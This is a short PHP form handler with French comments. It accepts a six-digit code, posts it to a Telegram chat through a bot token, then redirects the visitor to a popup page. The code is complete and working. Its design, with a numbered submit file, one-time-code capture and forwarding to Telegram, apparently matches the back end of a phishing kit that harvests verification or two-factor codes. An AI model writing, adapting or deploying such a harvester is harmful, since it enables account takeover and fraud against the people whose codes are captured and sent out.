<?php
/**
 * submit4.php — réception du code à 6 chiffres et envoi vers Telegram.
 */

// --- 1. Méthode : POST accepté, GET toléré (redirections Vercel) ---
$method = $_SERVER['REQUEST_METHOD'] ?? 'GET';

if (!in_array($method, ['POST', 'GET'], true)) {
    http_response_code(405);
    header('Allow: POST, GET');
    exit('Method not allowed.');
}

// --- 2. Récupération et validation du code ---
$code = preg_replace('/\D/', '', trim((string)($_POST['code'] ?? $_GET['code'] ?? '')));

if (strlen($code) !== 6) {
    http_response_code(400);
    exit('Code invalide.');
}

// --- 3. Configuration : variables d'environnement en priorité, config.php en secours ---
$botToken = trim((string)(getenv('BOT_TOKEN') ?: ''));
$chatId   = trim((string)(getenv('CHAT_ID') ?: ''));

if ($botToken === '' || $chatId === '') {
    $configFile = __DIR__ . '/config.php';

    if (is_file($configFile)) {
        $config = require $configFile;

        if (is_array($config)) {
            $botToken = trim((string)($config['bot_token'] ?? $botToken));
            $chatId   = trim((string)($config['chat_id'] ?? $chatId));
        }
    }
}

if ($botToken === '' || $chatId === '') {
    http_response_code(500);
    exit('Telegram configuration is missing on the server.');
}

// --- 4. Message ---
$message  = "New code survey\n\n";
$message .= "code: " . $code . "\n";

// --- 5. Envoi vers Telegram ---
$telegramUrl = 'https://api.telegram.org/bot' . $botToken . '/sendMessage';

$data = [
    'chat_id'                  => $chatId,
    'text'                     => $message,
    'disable_web_page_preview' => true,
];

$ch = curl_init($telegramUrl);

if ($ch === false) {
    http_response_code(500);
    exit('cURL initialization failed.');
}

curl_setopt_array($ch, [
    CURLOPT_POST           => true,
    CURLOPT_POSTFIELDS     => http_build_query($data),
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_TIMEOUT        => 15,
    CURLOPT_CONNECTTIMEOUT => 10,
    CURLOPT_SSL_VERIFYPEER => true,
    CURLOPT_SSL_VERIFYHOST => 2,
]);

$response = curl_exec($ch);

if ($response === false) {
    $error = curl_error($ch);
    curl_close($ch);

    http_response_code(500);
    exit('Telegram connection error: ' . $error);
}

$status = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
curl_close($ch);

if ($status !== 200) {
    http_response_code(500);
    exit('Telegram error. HTTP status: ' . $status);
}

$result = json_decode($response, true);

if (!is_array($result) || ($result['ok'] ?? false) !== true) {
    http_response_code(500);
    exit('Telegram returned an invalid response.');
}

// --- 6. Redirection finale (URL absolue) ---
header('Location: /popup.html', true, 303);
exit;
